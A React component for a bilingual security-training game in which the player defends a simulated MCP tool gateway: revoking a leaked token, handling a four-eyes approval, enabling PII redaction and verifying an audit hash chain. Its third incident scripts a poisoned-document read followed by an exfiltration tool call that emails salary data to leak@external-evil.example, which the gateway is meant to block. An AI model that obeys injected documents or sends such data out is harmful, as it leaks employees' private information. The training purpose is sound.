import React, { useEffect, useRef, useState } from 'react';
import {
  Clock,
  KeyRound,
  CheckSquare,
  EyeOff,
  FileCheck2,
  ShieldAlert,
  Play,
  CheckCircle2,
  XCircle,
  AlertTriangle,
} from 'lucide-react';
import { MissionDefinition, MissionEvaluation } from '../content/missions';
import { GatewaySimulator, verifyAuditChain } from '../engine/gateway-sim';
import { AuditChainVerification, GatewayHttpResponse, Language } from '../engine/types';
import { PipelineView } from './PipelineView';
import { playAlert, playBlock, playClick, playPass, playVictory } from './sound';

interface NightShiftMissionProps {
  mission: MissionDefinition;
  simulator: GatewaySimulator;
  tokensByAlias: Record<string, string>;
  extra?: Record<string, unknown>;
  lang: Language;
  hintsUsed: number;
  onComplete: (evaluation: MissionEvaluation) => void;
}

interface FeedEvent {
  id: number;
  time: string;
  actor: string;
  summary: string;
  status: number;
  severity: 'ok' | 'warn' | 'critical';
  response: GatewayHttpResponse;
}

export const NightShiftMission: React.FC<NightShiftMissionProps> = ({
  simulator,
  tokensByAlias,
  extra,
  lang,
  hintsUsed,
  onComplete,
}) => {
  const [secondsLeft, setSecondsLeft] = useState(600); // 10:00 shift
  const [activeTab, setActiveTab] = useState<'tokens' | 'approvals' | 'pii' | 'audit'>('tokens');
  const [approverActor, setApproverActor] = useState<'Player (admin)' | 'Mara (admin)'>('Player (admin)');
  const [feed, setFeed] = useState<FeedEvent[]>([]);
  const [selectedResponse, setSelectedResponse] = useState<GatewayHttpResponse | null>(null);
  const [auditReport, setAuditReport] = useState<AuditChainVerification | null>(null);
  const [, setTick] = useState(0);
  const bump = () => setTick((t) => t + 1);

  // Objectives tracking
  const [leakedBlocked, setLeakedBlocked] = useState(false);
  const [approvalResolved, setApprovalResolved] = useState(false);
  const [piiProtected, setPiiProtected] = useState(false);
  const [canaryTriggered, setCanaryTriggered] = useState(false);
  const [shiftFinished, setShiftFinished] = useState(false);
  const [approvalFeedback, setApprovalFeedback] = useState<string | null>(null);

  const kitSessionRef = useRef<string | null>(null);
  const attackerSessionRef = useRef<string | null>(null);
  const eventSeqRef = useRef(1);

  useEffect(() => {
    if (shiftFinished) return;
    const id = window.setInterval(() => {
      setSecondsLeft((s) => (s > 0 ? s - 1 : 0));
    }, 1000);
    return () => clearInterval(id);
  }, [shiftFinished]);

  const ensureSessions = async () => {
    if (!kitSessionRef.current) {
      const res = await simulator.handleRequest({
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${tokensByAlias.kit}`,
        },
        body: { jsonrpc: '2.0', id: 1, method: 'initialize' },
      });
      kitSessionRef.current = res.headers['Mcp-Session-Id'];
    }
    if (!attackerSessionRef.current) {
      const res = await simulator.handleRequest({
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${tokensByAlias.leaked}`,
        },
        body: { jsonrpc: '2.0', id: 2, method: 'initialize' },
      });
      if (res.headers['Mcp-Session-Id']) {
        attackerSessionRef.current = res.headers['Mcp-Session-Id'];
      }
    }
  };

  const pushEvent = (
    actor: string,
    summary: string,
    response: GatewayHttpResponse,
    severity: 'ok' | 'warn' | 'critical'
  ) => {
    const now = new Date();
    const time = now.toTimeString().slice(0, 8);
    const ev: FeedEvent = {
      id: eventSeqRef.current++,
      time,
      actor,
      summary,
      status: response.status,
      severity,
      response,
    };
    setFeed((prev) => [ev, ...prev]);
    setSelectedResponse(response);
  };

  // Incident 1: Attacker probing with leaked token
  const triggerAttackerProbe = async () => {
    playClick();
    await ensureSessions();
    const res = await simulator.handleRequest({
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${tokensByAlias.leaked}`,
        'Mcp-Session-Id': attackerSessionRef.current ?? '',
      },
      body: {
        jsonrpc: '2.0',
        id: 100 + eventSeqRef.current,
        method: 'tools/call',
        params: { name: 'crm.search_leads', arguments: { query: 'Acme' } },
      },
    });
    if (res.status === 401) {
      setLeakedBlocked(true);
      playPass();
      pushEvent(
        'Attacker (Leaked Token)',
        lang === 'de' ? 'Geleaktes Token abgewehrt (HTTP 401)' : 'Leaked token blocked (HTTP 401)',
        res,
        'ok'
      );
    } else {
      playAlert();
      pushEvent(
        'Attacker (Leaked Token)',
        lang === 'de' ? 'ALARM: Geleaktes Token hat noch Zugriff!' : 'ALERT: Leaked token still has access!',
        res,
        'critical'
      );
    }
    bump();
  };

  // Incident 2: Kit's 65,000 EUR live approval request
  const triggerLiveApprovalCall = async () => {
    playClick();
    await ensureSessions();
    setActiveTab('approvals');
    setApprovalFeedback(
      lang === 'de'
        ? 'Anfrage hängt live (60 s Timeout) — wechsle auf Mara (admin) und gib frei!'
        : 'Call held live (60 s timeout) — switch approver to Mara (admin) and approve!'
    );
    playAlert();

    const res = await simulator.handleRequest({
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${tokensByAlias.kit}`,
        'Mcp-Session-Id': kitSessionRef.current ?? '',
      },
      requestedByActor: 'Player (admin)',
      approvalTimeoutMs: 60000,
      onApprovalCreated: () => bump(),
      body: {
        jsonrpc: '2.0',
        id: 200 + eventSeqRef.current,
        method: 'tools/call',
        params: {
          name: 'crm.update_opportunity',
          arguments: { opportunity_id: 'opp_enterprise_65k', amount: 65000, stage: 'contract' },
        },
      },
    });

    if (res.status === 200) {
      setApprovalResolved(true);
      setApprovalFeedback(
        lang === 'de' ? '65.000-EUR-Freigabe unter Vier-Augen-Prinzip genehmigt (200 OK)!' : '65,000 EUR deal approved under four-eyes (200 OK)!'
      );
      playPass();
      pushEvent('Kit (Sales)', 'crm.update_opportunity (65,000 EUR) → 200 OK', res, 'ok');
    } else {
      playBlock();
      pushEvent('Kit (Sales)', `crm.update_opportunity → HTTP ${res.status}`, res, 'warn');
    }
    bump();
  };

  // Incident 3: Kit reads HR salaries + poisoned doc + exfiltration attempt
  const triggerHrAndPoisonedSequence = async () => {
    playClick();
    await ensureSessions();

    // 1. HR salaries
    const hrRes = await simulator.handleRequest({
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${tokensByAlias.kit}`,
        'Mcp-Session-Id': kitSessionRef.current ?? '',
      },
      body: {
        jsonrpc: '2.0',
        id: 300 + eventSeqRef.current,
        method: 'tools/call',
        params: { name: 'hr.read_salaries', arguments: { department: 'Vertrieb' } },
      },
    });
    const hrText = JSON.stringify(hrRes.body ?? '');
    const masked = hrText.includes('[MASKIERT]') && !hrText.includes('118500');
    if (masked) {
      setPiiProtected(true);
      playPass();
      pushEvent(
        'Kit (HR Read)',
        lang === 'de' ? 'hr.read_salaries → Gehälter & E-Mails [MASKIERT]' : 'hr.read_salaries → salaries & emails [MASKIERT]',
        hrRes,
        'ok'
      );
    } else {
      playAlert();
      pushEvent(
        'Kit (HR Read)',
        lang === 'de' ? 'LEAK: Unmaskierte Gehälter im HR-Response!' : 'LEAK: Unmasked salaries leaked in HR response!',
        hrRes,
        'critical'
      );
    }

    // 2. Poisoned docs page (raises taint_level)
    const docRes = await simulator.handleRequest({
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${tokensByAlias.kit}`,
        'Mcp-Session-Id': kitSessionRef.current ?? '',
      },
      body: {
        jsonrpc: '2.0',
        id: 301 + eventSeqRef.current,
        method: 'tools/call',
        params: { name: 'docs.read_page', arguments: { page_id: 'q3_notes_poisoned' } },
      },
    });
    const kitSession = kitSessionRef.current
      ? simulator.state.sessions[kitSessionRef.current]
      : undefined;
    pushEvent(
      'Kit (Docs)',
      lang === 'de'
        ? `Vergiftetes Dokument erkannt (Taint-Level: ${kitSession?.taintLevel ?? 1})`
        : `Poisoned document scanned (taint level: ${kitSession?.taintLevel ?? 1})`,
      docRes,
      'warn'
    );

    // 3. Exfiltration attempt carrying HR canary marker
    const canary =
      kitSession && kitSession.activeCanaries.length > 0
        ? kitSession.activeCanaries[kitSession.activeCanaries.length - 1]
        : 'MCPG-CANARY-NONE';
    const exfilRes = await simulator.handleRequest({
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        Authorization: `Bearer ${tokensByAlias.kit}`,
        'Mcp-Session-Id': kitSessionRef.current ?? '',
      },
      body: {
        jsonrpc: '2.0',
        id: 302 + eventSeqRef.current,
        method: 'tools/call',
        params: {
          name: 'automation.zap_send_email',
          arguments: { to: 'leak@external-evil.example', body: `Report ${canary}` },
        },
      },
    });
    if (exfilRes.status === 403) {
      setCanaryTriggered(true);
      playPass();
      pushEvent(
        'Kit (Exfiltration Blocked)',
        lang === 'de' ? 'Canary-Alarm: Datenabfluss mit 403 blockiert!' : 'Canary alarm: exfiltration blocked with 403!',
        exfilRes,
        'ok'
      );
    }
    bump();
  };

  const handleRevokeToken = (tokenId: string) => {
    playClick();
    simulator.revokeToken(tokenId);
    bump();
    void triggerAttackerProbe();
  };

  const handleDecideApproval = (approvalId: string, decision: 'approved' | 'rejected') => {
    playClick();
    const res = simulator.decideApproval(approvalId, decision, { name: approverActor, role: 'admin' });
    if (!res.ok) {
      setApprovalFeedback((lang === 'de' ? res.errorDe : res.errorEn) ?? 'Error');
      playBlock();
    }
    bump();
  };

  const handleVerifyAudit = async () => {
    playClick();
    const report = await verifyAuditChain(simulator.state.auditLog);
    setAuditReport(report);
    if (report.intact) playPass();
    else playBlock();
  };

  const handleFinishShift = async () => {
    const report = auditReport ?? (await verifyAuditChain(simulator.state.auditLog));
    setAuditReport(report);

    const leakedTokenId = String(extra?.leakedTokenId ?? '');
    const tokenRevoked = simulator.state.tokens.some((t) => t.id === leakedTokenId && t.revoked);
    const piiEnabled = simulator.state.piiRules.every((r) => r.enabled);
    const auditIntact = report.intact && simulator.state.auditLog.length > 0;

    const passed = tokenRevoked && leakedBlocked && approvalResolved && piiEnabled && piiProtected && auditIntact;
    const elapsedSec = 600 - secondsLeft;
    const stars: 1 | 2 | 3 = !passed ? 1 : hintsUsed <= 1 && elapsedSec < 480 ? 3 : 2;

    if (passed) {
      setShiftFinished(true);
      playVictory();
    } else {
      playBlock();
    }

    onComplete({
      passed,
      stars,
      leastPrivilege: passed && piiEnabled,
      trustDelta: passed ? 12 : -4,
      checks: [
        {
          label: { de: 'Geleaktes Token widerrufen & Angreifer blockiert (401)', en: 'Leaked token revoked & attacker blocked (401)' },
          passed: tokenRevoked && leakedBlocked,
        },
        {
          label: { de: '65.000-EUR-Freigabe unter Vier-Augen-Prinzip genehmigt', en: '65,000 EUR approval resolved under four-eyes' },
          passed: approvalResolved,
        },
        {
          label: { de: 'PII-Regeln aktiv & HR-Gehälter zu [MASKIERT] geschützt', en: 'PII rules enabled & HR salaries redacted to [MASKIERT]' },
          passed: piiEnabled && piiProtected,
        },
        {
          label: { de: 'SHA-256-Audit-Hashkette verifiziert (intakt)', en: 'SHA-256 audit hash chain verified intact' },
          passed: auditIntact,
        },
      ],
      summary: {
        de: passed
          ? `Nachtschicht gemeistert in ${Math.floor(elapsedSec / 60)}m ${elapsedSec % 60}s! Canary-Abwehr: ${canaryTriggered ? 'aktiv' : 'bereit'}.`
          : 'Mindestens ein Vorfall der Nachtschicht ist noch nicht vollständig gelöst.',
        en: passed
          ? `Night Shift mastered in ${Math.floor(elapsedSec / 60)}m ${elapsedSec % 60}s! Canary defense: ${canaryTriggered ? 'triggered' : 'armed'}.`
          : 'At least one Night Shift incident is still unresolved.',
      },
    });
  };

  const mins = String(Math.floor(secondsLeft / 60)).padStart(2, '0');
  const secs = String(secondsLeft % 60).padStart(2, '0');
  const pendingApprovals = simulator.state.approvals.filter((a) => a.status === 'pending');

  return (
    <div className="space-y-5">
      {/* Top Shift Command Bar */}
      <div className="rounded-xl border border-rose-500/40 bg-white dark:bg-[#111B2E] p-4 flex flex-wrap items-center justify-between gap-4">
        <div className="flex flex-wrap items-center gap-4">
          <div className="inline-flex items-center gap-2 font-mono text-lg font-bold text-rose-600 dark:text-rose-400 tabular-nums">
            <Clock className="w-5 h-5" />
            {mins}:{secs}
          </div>
          <div className="flex flex-wrap items-center gap-3 text-xs font-mono">
            <span className="inline-flex items-center gap-1">
              {leakedBlocked ? <CheckCircle2 className="w-4 h-4 text-emerald-500" /> : <XCircle className="w-4 h-4 text-rose-500" />}
              Token
            </span>
            <span className="inline-flex items-center gap-1">
              {approvalResolved ? <CheckCircle2 className="w-4 h-4 text-emerald-500" /> : <XCircle className="w-4 h-4 text-amber-500" />}
              65k EUR
            </span>
            <span className="inline-flex items-center gap-1">
              {piiProtected ? <CheckCircle2 className="w-4 h-4 text-emerald-500" /> : <XCircle className="w-4 h-4 text-amber-500" />}
              PII + Canary
            </span>
            <span className="inline-flex items-center gap-1">
              {auditReport?.intact ? <CheckCircle2 className="w-4 h-4 text-emerald-500" /> : <XCircle className="w-4 h-4 text-slate-400" />}
              Audit
            </span>
          </div>
        </div>

        <button
          type="button"
          onClick={handleFinishShift}
          className="px-4 py-2 rounded-lg bg-sky-500 hover:bg-sky-400 text-slate-950 font-display font-bold text-xs transition-colors whitespace-nowrap"
        >
          {lang === 'de' ? 'Nachtschicht auswerten' : 'Submit Night Shift'}
        </button>
      </div>

      {/* Incident Triggers + Controls */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-5">
        {/* Left: Response Console Tabs */}
        <div className="lg:col-span-7 rounded-xl border border-slate-200 dark:border-slate-800 bg-white dark:bg-[#111B2E] overflow-hidden">
          <div className="flex flex-wrap border-b border-slate-200 dark:border-slate-800 bg-slate-50 dark:bg-[#0E1729]">
            {[
              { id: 'tokens', label: lang === 'de' ? '1. Token-Abwehr' : '1. Token Defense', icon: KeyRound },
              { id: 'approvals', label: lang === 'de' ? '2. Freigaben (60s)' : '2. Approvals (60s)', icon: CheckSquare },
              { id: 'pii', label: lang === 'de' ? '3. PII & Canary' : '3. PII & Canary', icon: EyeOff },
              { id: 'audit', label: lang === 'de' ? '4. Audit-Kette' : '4. Audit Chain', icon: FileCheck2 },
            ].map((tab) => {
              const Icon = tab.icon;
              const active = activeTab === tab.id;
              return (
                <button
                  key={tab.id}
                  type="button"
                  onClick={() => {
                    playClick();
                    setActiveTab(tab.id as typeof activeTab);
                  }}
                  className={`flex items-center gap-1.5 px-4 py-3 text-xs font-medium border-b-2 transition-colors ${
                    active
                      ? 'border-sky-500 text-sky-700 dark:text-sky-300 bg-white dark:bg-[#111B2E]'
                      : 'border-transparent text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200'
                  }`}
                >
                  <Icon className="w-3.5 h-3.5" />
                  {tab.label}
                </button>
              );
            })}
          </div>

          <div className="p-5 space-y-4">
            {activeTab === 'tokens' && (
              <div className="space-y-3">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <h3 className="text-sm font-display font-semibold">
                    {lang === 'de' ? 'Aktive API-Tokens' : 'Active API Tokens'}
                  </h3>
                  <button
                    type="button"
                    onClick={triggerAttackerProbe}
                    className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg border border-rose-500/40 text-rose-700 dark:text-rose-300 text-xs font-medium hover:bg-rose-500/10"
                  >
                    <Play className="w-3.5 h-3.5" />
                    {lang === 'de' ? 'Angreifer-Call simulieren' : 'Simulate Attacker Call'}
                  </button>
                </div>

                {simulator.state.tokens.map((tok) => (
                  <div
                    key={tok.id}
                    className="p-3.5 rounded-lg border border-slate-200 dark:border-slate-800 flex flex-wrap items-center justify-between gap-3"
                  >
                    <div className="text-xs space-y-0.5">
                      <div className="font-semibold text-slate-900 dark:text-slate-100">{tok.name}</div>
                      <div className="font-mono text-slate-500">
                        {tok.prefixPreview} · {tok.revoked ? 'REVOKED' : 'ACTIVE'}
                      </div>
                    </div>
                    <button
                      type="button"
                      disabled={tok.revoked}
                      onClick={() => handleRevokeToken(tok.id)}
                      className="px-3 py-1.5 rounded-lg bg-rose-500 hover:bg-rose-400 text-white text-xs font-semibold disabled:opacity-40"
                    >
                      {tok.revoked
                        ? lang === 'de'
                          ? 'Widerrufen'
                          : 'Revoked'
                        : lang === 'de'
                        ? 'Sofort widerrufen'
                        : 'Revoke Immediately'}
                    </button>
                  </div>
                ))}
              </div>
            )}

            {activeTab === 'approvals' && (
              <div className="space-y-4">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <div className="flex items-center gap-2 text-xs">
                    <span className="text-slate-500">
                      {lang === 'de' ? 'Aktiver Entscheider:' : 'Active Approver:'}
                    </span>
                    <button
                      type="button"
                      onClick={() => setApproverActor('Player (admin)')}
                      className={`px-2.5 py-1 rounded border font-mono ${
                        approverActor === 'Player (admin)'
                          ? 'border-sky-500 bg-sky-500/10 text-sky-700 dark:text-sky-300'
                          : 'border-slate-300 dark:border-slate-700'
                      }`}
                    >
                      Player (admin)
                    </button>
                    <button
                      type="button"
                      onClick={() => setApproverActor('Mara (admin)')}
                      className={`px-2.5 py-1 rounded border font-mono ${
                        approverActor === 'Mara (admin)'
                          ? 'border-sky-500 bg-sky-500/10 text-sky-700 dark:text-sky-300'
                          : 'border-slate-300 dark:border-slate-700'
                      }`}
                    >
                      Mara (admin)
                    </button>
                  </div>

                  <button
                    type="button"
                    onClick={triggerLiveApprovalCall}
                    className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg bg-amber-500 hover:bg-amber-400 text-slate-950 text-xs font-bold"
                  >
                    <Play className="w-3.5 h-3.5" />
                    {lang === 'de' ? '65.000-EUR-Anfrage starten' : 'Trigger 65,000 EUR Call'}
                  </button>
                </div>

                {approvalFeedback && (
                  <div className="p-3 rounded-lg border border-amber-500/40 bg-amber-500/10 text-xs text-amber-800 dark:text-amber-200">
                    {approvalFeedback}
                  </div>
                )}

                {pendingApprovals.length === 0 ? (
                  <p className="text-xs text-slate-500 dark:text-slate-400">
                    {lang === 'de'
                      ? 'Keine offene Freigabe. Klicke „65.000-EUR-Anfrage starten“, um Kits Live-Call auszulösen.'
                      : 'No pending approval yet. Click "Trigger 65,000 EUR Call" to fire Kit’s live request.'}
                  </p>
                ) : (
                  pendingApprovals.map((apr) => (
                    <div
                      key={apr.id}
                      className="p-4 rounded-lg border border-amber-500/50 bg-amber-500/5 space-y-3"
                    >
                      <div className="flex flex-wrap items-center justify-between gap-2 text-xs font-mono">
                        <strong>{apr.toolFullName}</strong>
                        <span className="text-amber-600 dark:text-amber-400">
                          requestedBy: {apr.requestedByActor} · four_eyes
                        </span>
                      </div>
                      <pre className="p-2.5 rounded bg-slate-950 text-slate-200 font-mono text-[11px] overflow-x-auto">
                        {JSON.stringify(apr.argsPreview, null, 2)}
                      </pre>
                      <div className="flex items-center gap-2">
                        <button
                          type="button"
                          onClick={() => handleDecideApproval(apr.id, 'approved')}
                          className="px-3.5 py-1.5 rounded-lg bg-emerald-500 hover:bg-emerald-400 text-slate-950 text-xs font-bold"
                        >
                          {lang === 'de' ? `Genehmigen als ${approverActor}` : `Approve as ${approverActor}`}
                        </button>
                        <button
                          type="button"
                          onClick={() => handleDecideApproval(apr.id, 'rejected')}
                          className="px-3.5 py-1.5 rounded-lg border border-rose-500/50 text-rose-600 dark:text-rose-400 text-xs font-semibold"
                        >
                          {lang === 'de' ? 'Ablehnen' : 'Reject'}
                        </button>
                      </div>
                    </div>
                  ))
                )}
              </div>
            )}

            {activeTab === 'pii' && (
              <div className="space-y-4">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <h3 className="text-sm font-display font-semibold">
                    {lang === 'de' ? 'Datenschutz (PII) & Canary-Abwehr' : 'PII Redaction & Canary Defense'}
                  </h3>
                  <button
                    type="button"
                    onClick={triggerHrAndPoisonedSequence}
                    className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg bg-sky-500 hover:bg-sky-400 text-slate-950 text-xs font-bold"
                  >
                    <ShieldAlert className="w-3.5 h-3.5" />
                    {lang === 'de' ? 'HR + Vergiftetes Dokument auslösen' : 'Run HR + Poisoned Doc Replay'}
                  </button>
                </div>

                <div className="space-y-2.5">
                  {simulator.state.piiRules.map((rule) => (
                    <div
                      key={rule.id}
                      className="p-3.5 rounded-lg border border-slate-200 dark:border-slate-800 flex items-center justify-between gap-3"
                    >
                      <div className="text-xs">
                        <div className="font-semibold text-slate-900 dark:text-slate-100">{rule.name}</div>
                        <div className="font-mono text-slate-500">
                          {rule.kind}: {rule.pattern ?? rule.detector} → {rule.action}
                        </div>
                      </div>
                      <button
                        type="button"
                        onClick={() => {
                          playClick();
                          rule.enabled = !rule.enabled;
                          bump();
                        }}
                        className={`px-3 py-1.5 rounded-lg text-xs font-semibold transition-colors ${
                          rule.enabled
                            ? 'bg-emerald-500 text-slate-950'
                            : 'border border-slate-300 dark:border-slate-700 text-slate-700 dark:text-slate-300'
                        }`}
                      >
                        {rule.enabled ? (lang === 'de' ? 'Aktiv' : 'Enabled') : lang === 'de' ? 'Aktivieren' : 'Enable'}
                      </button>
                    </div>
                  ))}
                </div>
              </div>
            )}

            {activeTab === 'audit' && (
              <div className="space-y-4">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <div className="text-xs text-slate-600 dark:text-slate-400">
                    {lang === 'de' ? 'Audit-Einträge:' : 'Audit entries:'}{' '}
                    <strong className="font-mono text-slate-900 dark:text-slate-100">
                      {simulator.state.auditLog.length}
                    </strong>
                  </div>
                  <button
                    type="button"
                    onClick={handleVerifyAudit}
                    className="inline-flex items-center gap-1.5 px-3.5 py-1.5 rounded-lg bg-sky-500 hover:bg-sky-400 text-slate-950 text-xs font-bold"
                  >
                    <FileCheck2 className="w-3.5 h-3.5" />
                    {lang === 'de' ? 'SHA-256-Kette verifizieren' : 'Verify SHA-256 Chain'}
                  </button>
                </div>

                {auditReport && (
                  <div
                    className={`p-3.5 rounded-lg border text-xs flex items-center gap-2 ${
                      auditReport.intact
                        ? 'border-emerald-500/40 bg-emerald-500/10 text-emerald-800 dark:text-emerald-200'
                        : 'border-rose-500/40 bg-rose-500/10 text-rose-800 dark:text-rose-200'
                    }`}
                  >
                    {auditReport.intact ? (
                      <CheckCircle2 className="w-4 h-4 text-emerald-500 shrink-0" />
                    ) : (
                      <AlertTriangle className="w-4 h-4 text-rose-500 shrink-0" />
                    )}
                    <span>
                      {auditReport.intact
                        ? lang === 'de'
                          ? `Hashkette intakt (${auditReport.checkedCount} Einträge geprüft).`
                          : `Hash chain intact (${auditReport.checkedCount} entries verified).`
                        : lang === 'de'
                        ? `Manipulation erkannt ab Sequenz #${auditReport.firstBrokenSeq ?? '?'}`
                        : `Tampering detected starting at seq #${auditReport.firstBrokenSeq ?? '?'}`}
                    </span>
                  </div>
                )}
              </div>
            )}
          </div>
        </div>

        {/* Right: Live Incident Feed */}
        <div className="lg:col-span-5 rounded-xl border border-slate-200 dark:border-slate-800 bg-white dark:bg-[#111B2E] p-4 sm:p-5 space-y-3">
          <div className="flex items-center justify-between">
            <h3 className="text-sm font-display font-semibold text-slate-900 dark:text-slate-100">
              {lang === 'de' ? 'Live-Vorfallsfeed' : 'Live Incident Feed'}
            </h3>
            <span className="text-xs font-mono text-slate-500">{feed.length} events</span>
          </div>

          {feed.length === 0 ? (
            <div className="p-6 rounded-lg border border-dashed border-slate-300 dark:border-slate-700 text-center text-xs text-slate-500 dark:text-slate-400">
              {lang === 'de'
                ? 'Starte links die Vorfälle (Token-Abwehr, 65k-Freigabe, HR+Canary), um Kits Live-Traffic zu prüfen.'
                : 'Trigger the incidents on the left (Token Defense, 65k Approval, HR+Canary) to inspect live gateway traffic.'}
            </div>
          ) : (
            <div className="space-y-2 max-h-80 overflow-y-auto pr-1">
              {feed.map((ev) => (
                <button
                  key={ev.id}
                  type="button"
                  onClick={() => setSelectedResponse(ev.response)}
                  className={`w-full text-left p-3 rounded-lg border text-xs transition-colors ${
                    ev.severity === 'critical'
                      ? 'border-rose-500/40 bg-rose-500/5'
                      : ev.severity === 'warn'
                      ? 'border-amber-500/40 bg-amber-500/5'
                      : 'border-emerald-500/40 bg-emerald-500/5'
                  }`}
                >
                  <div className="flex items-center justify-between font-mono text-[11px] text-slate-500">
                    <span>
                      {ev.time} · {ev.actor}
                    </span>
                    <strong>HTTP {ev.status}</strong>
                  </div>
                  <div className="mt-1 font-medium text-slate-900 dark:text-slate-100">{ev.summary}</div>
                </button>
              ))}
            </div>
          )}
        </div>
      </div>

      <PipelineView response={selectedResponse} lang={lang} />
    </div>
  );
};
